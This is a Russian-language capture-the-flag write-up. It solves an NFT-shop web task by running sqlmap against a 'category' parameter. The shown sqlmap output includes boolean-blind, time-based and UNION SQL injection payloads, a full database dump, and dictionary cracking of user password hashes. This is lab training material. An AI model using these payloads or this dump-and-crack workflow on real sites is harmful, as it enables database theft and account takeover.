<img width="1053" height="283" alt="2026-09-05_07-04-49" src="https://github.com/user-attachments/assets/6c2a9c7e-f725-4db7-bca2-1dec21b0d20a" />

Решение:
Зайдя на данный домен мы видим:
<img width="1920" height="973" alt="2026-09-05_07-07-33" src="https://github.com/user-attachments/assets/3faa87cf-c2a6-4a62-a076-db401fbc28a7" />
Здесь есть активные вкладки - вход и разные категории NFT. Зайдя в какую либо категорию, мы можем заметить, что адресная строка в этих выкладках выглядит как:
```text
  http://task.duckerz.ru:21010/?category=All
```
Очень похоже на то, что можно использовать SQL-инъекции. Так как это не полный ход моих действий, а райтап, то и напишу сразу вариант, который мне помог решить этот таск.

Я использовал sqlmap с определёнными настройками, что и помогло мне вывести, я думаю, полную информацию о всех таблицах:
```bash
    └─$ sqlmap -u "http://task.duckerz.ru:21010/index.php?category=All" \
    --level=5 --risk=3 --batch --all --random-agent
          ___
         __H__                                                                                                                                                 
   ___ ___[']_____ ___ ___  {1.10.8#stable}                                                                                                                    
  |_ -| . [,]     | .'| . |                                                                                                                                    
  |___|_  [.]_|_|_|__,|  _|                                                                                                                                    
        |_|V...       |_|   https://sqlmap.org                                                                                                                 
  
  [!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illegal. It is the end user's responsibility to obey all applicable local, state and federal laws. Developers assume no liability and are not responsible for any misuse or damage caused by this program
  
  [*] starting @ 16:42:15 /2026-09-04/
  
  [16:42:15] [INFO] fetched random HTTP User-Agent header value 'Mozilla/5.0 (X11; CrOS x86_64 14541.0.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' from file '/usr/share/sqlmap/data/txt/user-agents.txt'                                                                                     
  [16:42:15] [INFO] testing connection to the target URL
  [16:42:15] [INFO] testing if the target URL content is stable
  [16:42:16] [INFO] target URL content is stable
  [16:42:16] [INFO] testing if GET parameter 'category' is dynamic
  [16:42:16] [INFO] GET parameter 'category' appears to be dynamic
  [16:42:16] [WARNING] heuristic (basic) test shows that GET parameter 'category' might not be injectable
  [16:42:16] [INFO] testing for SQL injection on GET parameter 'category'
  [16:42:16] [INFO] testing 'AND boolean-based blind - WHERE or HAVING clause'
  [16:42:18] [INFO] testing 'OR boolean-based blind - WHERE or HAVING clause'
  [16:42:18] [INFO] GET parameter 'category' appears to be 'OR boolean-based blind - WHERE or HAVING clause' injectable 
  [16:42:18] [INFO] heuristic (extended) test shows that the back-end DBMS could be 'SQLite' 
  it looks like the back-end DBMS is 'SQLite'. Do you want to skip test payloads specific for other DBMSes? [Y/n] Y
  [16:42:18] [INFO] testing 'SQLite >= 3.9 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (JSON path)'
  [16:42:18] [INFO] testing 'SQLite >= 3.9 OR error-based - WHERE or HAVING clause (JSON path)'
  [16:42:18] [INFO] testing 'Generic inline queries'
  [16:42:18] [INFO] testing 'SQLite inline queries'
  [16:42:18] [INFO] testing 'SQLite > 2.0 stacked queries (heavy query - comment)'
  [16:42:18] [INFO] testing 'SQLite > 2.0 stacked queries (heavy query)'
  [16:42:18] [INFO] testing 'SQLite > 2.0 AND time-based blind (heavy query)'
  [16:42:18] [INFO] testing 'SQLite > 2.0 OR time-based blind (heavy query)'
  [16:44:19] [INFO] GET parameter 'category' appears to be 'SQLite > 2.0 OR time-based blind (heavy query)' injectable 
  [16:44:19] [INFO] testing 'Generic UNION query (NULL) - 1 to 20 columns'
  [16:44:19] [INFO] automatically extending ranges for UNION query injection technique tests as there is at least one other (potential) technique found
  [16:44:19] [INFO] target URL appears to be UNION injectable with 4 columns
  [16:44:19] [WARNING] reflective value(s) found and filtering out
  [16:44:19] [INFO] GET parameter 'category' is 'Generic UNION query (NULL) - 1 to 20 columns' injectable
  [16:44:19] [WARNING] in OR boolean-based injection cases, please consider usage of switch '--drop-set-cookie' if you experience any problems during data retrieval
  GET parameter 'category' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
  sqlmap identified the following injection point(s) with a total of 176 HTTP(s) requests:
  ---
  Parameter: category (GET)
      Type: boolean-based blind
      Title: OR boolean-based blind - WHERE or HAVING clause
      Payload: category=-6851' OR 4661=4661-- wjLj
  
      Type: time-based blind
      Title: SQLite > 2.0 OR time-based blind (heavy query)
      Payload: category=All' OR 4082=LIKE(CHAR(65,66,67,68,69,70,71),UPPER(HEX(RANDOMBLOB(500000000/2))))-- BjIU
  
      Type: UNION query
      Title: Generic UNION query (NULL) - 4 columns
      Payload: category=All' UNION ALL SELECT NULL,NULL,CHAR(113,107,112,98,113)||CHAR(116,113,121,121,120,121,101,83,119,67,103,73,90,82,119,71,68,103,104,69,72,109,118,114,69,115,85,116,121,88,121,78,107,105,109,68,65,118,65,99)||CHAR(113,120,112,112,113),NULL-- hkjA
  ---
  [16:44:19] [INFO] the back-end DBMS is SQLite
  [16:44:19] [INFO] fetching banner
  web server operating system: Linux Debian
  web application technology: Apache 2.4.54, PHP 7.4.33
  back-end DBMS: SQLite
  banner: '3.34.1'
  [16:44:19] [WARNING] on SQLite it is not possible to enumerate the current user
  [16:44:19] [WARNING] on SQLite it is not possible to get name of the current database
  [16:44:19] [WARNING] on SQLite it is not possible to enumerate the hostname
  [16:44:19] [WARNING] on SQLite the current user has all privileges
  current user is DBA: True
  [16:44:19] [WARNING] on SQLite it is not possible to enumerate the users
  [16:44:19] [WARNING] on SQLite it is not possible to enumerate the user password hashes
  [16:44:19] [WARNING] on SQLite it is not possible to enumerate the user privileges
  [16:44:19] [WARNING] enumeration of roles is not supported on SQLite; sqlmap will enumerate privileges instead
  [16:44:19] [WARNING] on SQLite it is not possible to enumerate the user privileges
  [16:44:19] [INFO] sqlmap will dump entries of all tables from all databases now
  [16:44:19] [INFO] fetching tables for database: 'SQLite_masterdb'
  [16:44:19] [INFO] fetching columns for table 's3cret' 
  [16:44:19] [INFO] fetching entries for table 's3cret'
  Database: <current>
  Table: s3cret
  [1 entry]
  +----+----------------------------------------------+
  | id | fl4g                                         |
  +----+----------------------------------------------+
  | 1  | DUCKERZ{Plush_P3P3_w0nt_l3t_g0_of_h1s_H34RT} |
  +----+----------------------------------------------+
  
  [16:44:19] [INFO] table 'SQLite_masterdb.s3cret' dumped to CSV file '/home/_ZH_/.local/share/sqlmap/output/task.duckerz.ru/dump/SQLite_masterdb/s3cret.csv'
  [16:44:19] [INFO] fetching columns for table 'tools' 
  [16:44:19] [INFO] fetching entries for table 'tools'
  Database: <current>
  Table: tools
  [14 entries]
  +----+-------------------------------------------------------------------------------------------------+----------------------+------------------+-----------+
  | id | text                                                                                            | image                | title            | category  |
  +----+-------------------------------------------------------------------------------------------------+----------------------+------------------+-----------+
  | 1  | Model\nCloudy (2%)\n</br> Symbol\nOctopus (0.4%)\n</br> Backdrop\nSilver Blue (2%)              | static/images/1.png  | Spy Agaric       | Common    |
  | 2  | Model\nEmpty Silent (2.6%)\n</br>Symbol\nManta Ray (0.2%)</br>\nBackdrop\nRoman Silver (2%)     | static/images/2.png  | Trapped Heart\n  | Common    |
  | 3  | Model\nTropical (3%)\n</br>Symbol\nUnicorn (0.3%)</br>\nBackdrop\nPacific Cyan (1.5%)           | static/images/3.png  | Plush Pepe\n     | Legendary |
  | 4  | Model\nCrypto Boom (0.8%)</br>\nSymbol\nRam of Amun (1%)</br>\nBackdrop\nIvory White (2%)       | static/images/4.png  | Signet Ring\n    | Exclusive |
  | 5  | Model\nSmoothy (0.5%)\n</br>Symbol\nWhite Deer (0.5%)\n</br>Backdrop\nElectric Indigo (1%)      | static/images/5.png  | Jelly Bunny\n    | Common    |
  | 6  | Model\nCandy Luxe (3%)</br>\nSymbol\nThe Eye (0.5%)</br>\nBackdrop\nCyberpunk (2%)              | static/images/6.png  | Perfume Bottle\n | Exclusive |
  | 7  | Model\nNebula (2.5%)\n</br>Symbol\nPencil (0.2%)</br>\nBackdrop\nNavy Blue (2%)                 | static/images/7.png  | Scared Cat\n     | Rare      |
  | 8  | Model\nVaporwave (3%)</br>\nSymbol\nEikthyrnir (0.8%)\n</br>Backdrop\nBlack (2%)                | static/images/8.png  | Vintage Cigar\n  | Rare      |
  | 9  | Model\nPink Eye (3%)\n</br>Symbol\nIlluminati (2.4%)\n</br>Backdrop\nJade Green (1.5%)          | static/images/9.png  | Evil Eye\n       | Common    |
  | 10 | Model\nMilky Way (0.4%)\nSymbol\nShield (0.5%)\nBackdrop\nFandango (2%)                         | static/images/10.png | Spiced Wine\n    | Common    |
  | 11 | Model\nMoonstone (2.2%)</br>\nSymbol\nShiny Heart (0.8%)\n</br>Backdrop\nElectric Purple (1.5%) | static/images/11.png | Eternal Rose\n   | Rare      |
  | 12 | Model\nCount Croakula (0.5%)</br>\nSymbol\nFlying Witch (0.8%)\n</br>Backdrop\nFrench Blue (1%) | static/images/12.png | Kissed Frog\n    | Common    |
  | 13 | Model\nCartoon (1.5%)\n</br>Symbol\nShooting Star (0.2%)\n</br>Backdrop\nCarrot Juice (1.5%)    | static/images/13.png | Durov's Cap\n    | Legendary |
  | 14 | Model\nUnicorn Blood (1.5%)\n</br>Symbol\nSauron (2.4%)\n</br>Backdrop\nSapphire (2%)           | static/images/14.png | Magic Potion\n   | Rare      |
  +----+-------------------------------------------------------------------------------------------------+----------------------+------------------+-----------+
  
  [16:44:19] [INFO] table 'SQLite_masterdb.tools' dumped to CSV file '/home/_ZH_/.local/share/sqlmap/output/task.duckerz.ru/dump/SQLite_masterdb/tools.csv'
  [16:44:19] [INFO] fetching columns for table 'sqlite_sequence' 
  [16:44:19] [INFO] fetching entries for table 'sqlite_sequence'
  Database: <current>
  Table: sqlite_sequence
  [3 entries]
  +-----+--------+
  | seq | name   |
  +-----+--------+
  | 5   | users  |
  | 1   | s3cret |
  | 14  | tools  |
  +-----+--------+
  
  [16:44:19] [INFO] table 'SQLite_masterdb.sqlite_sequence' dumped to CSV file '/home/_ZH_/.local/share/sqlmap/output/task.duckerz.ru/dump/SQLite_masterdb/sqlite_sequence.csv'                                                                                                                                             
  [16:44:19] [INFO] fetching columns for table 'users' 
  [16:44:19] [INFO] fetching entries for table 'users'
  [16:44:19] [INFO] recognized possible password hashes in column 'password'
  do you want to store hashes to a temporary file for eventual further processing with other tools [y/N] N
  do you want to crack them via a dictionary-based attack? [Y/n/q] Y
  [16:44:19] [INFO] using hash method 'sha512_generic_passwd'
  what dictionary do you want to use?
  [1] default dictionary file '/usr/share/sqlmap/data/txt/wordlist.tx_' (press Enter)
  [2] custom dictionary file
  [3] file with list of dictionary files
  > 1
  [16:44:19] [INFO] using default dictionary
  do you want to use common password suffixes? (slow!) [y/N] N
  [16:44:19] [INFO] starting dictionary-based cracking (sha512_generic_passwd)
  [16:44:19] [INFO] starting 4 processes 
  [16:44:20] [INFO] cracked password '123456a' for user 'JohnDoe92'                                                                                           
  [16:44:20] [INFO] cracked password '131313' for user 'Sarah17'                                                                                              
  [16:44:21] [INFO] cracked password 'brianna' for user 'MaxPower55'                                                                                          
  [16:44:22] [INFO] cracked password 'pamela' for user 'Lily123'                                                                                              
  [16:44:23] [INFO] cracked password 'pass' for user 'admin'                                                                                                  
  Database: <current>                                                                                                                                         
  Table: users
  [5 entries]
  +----+--------------------------------------------------------------------------------------------------------------------------------------------+------------+
  | id | password                                                                                                                                   | username   |
  +----+--------------------------------------------------------------------------------------------------------------------------------------------+------------+
  | 1  | 5b722b307fce6c944905d132691d5e4a2214b7fe92b738920eb3fce3a90420a19511c3010a0e7712b054daef5b57bad59ecbd93b3280f210578f547f4aed4d25 (pass)    | admin      |
  | 2  | ce6abd3b1a78741eb95fbb3a660618903a8488ffced36e2f4cdef29fdd5f307353b2da5ae0ee45bea21ceba30e4a8e4b7c7c01ae80c0c2014259d4793fc1a685 (pamela)  | Lily123    |
  | 3  | da4642f0669ebb99cd94a764592a6558af1ef3f11841fe0d91f26557c8e7886f453387ba9f24b66e14e5b653c0258311b0824c9b2d67f69cadc3c63723f835d7 (brianna) | MaxPower55 |
  | 4  | 50cb3671349deb1aa26166cae4280ab75993b982ef67a87484499383a0a20b07aef70d3f66718ee47fabc78c60ae581a461901a4b54dff3cb95cd7822f8d1d04 (131313)  | Sarah17    |
  | 5  | fbe3d0c76a01499b44902c726b7618aca7d7a082b0895f5c32dc60699032c79e56ccb771437c40be54ed22ca742b765e8e75beafe0bfc2a517851c410dc6ad48 (123456a) | JohnDoe92  |
  +----+--------------------------------------------------------------------------------------------------------------------------------------------+------------+
  
  [16:44:24] [INFO] table 'SQLite_masterdb.users' dumped to CSV file '/home/_ZH_/.local/share/sqlmap/output/task.duckerz.ru/dump/SQLite_masterdb/users.csv'
  [16:44:24] [INFO] fetched data logged to text files under '/home/_ZH_/.local/share/sqlmap/output/task.duckerz.ru'
  
  [*] ending @ 16:44:24 /2026-09-04/

```
Вот мы и нашли секретную таблицу с флагом - DUCKERZ{Plush_P3P3_w0nt_l3t_g0_of_h1s_H34RT}
